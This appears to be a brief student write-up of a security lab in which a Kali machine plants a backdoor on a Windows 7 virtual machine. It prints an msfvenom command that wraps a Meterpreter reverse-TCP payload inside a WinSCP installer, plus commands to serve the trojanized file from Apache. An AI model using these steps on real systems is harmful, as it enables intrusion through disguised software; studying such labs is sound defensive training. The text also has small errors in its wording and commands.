In todays Lab, we were able to use a program and implement and backdoor program into the target virtual machine. This allowed the attacker to gain access to the attackers virtual machine. This was done using the Kali virtual machine, as the attacker, and the Windows 7 virtual machine, as the victim. The way we were able to do this was running some commands to gain access into the windows 7 machine.
Here are a few examples of commands used on Kali
************msfvenom  -x  WinSCP.exe  -p  windows/meterpreter/reverse_tcp  LHOST=X.X.X.X LPORT=8080  -f  exe  -o  WinSCP-3.8.5.exe************ -this commands activates msfvenom which is a powerful tool that makes it very easy to create backdoor programs
sudo cp WinSCP-3.8.5.exe /var/www/html -this copies the file to the root directory
sudo service apache2 start -this starts the web server
sudo server apache2 status - this checks the status of the web server



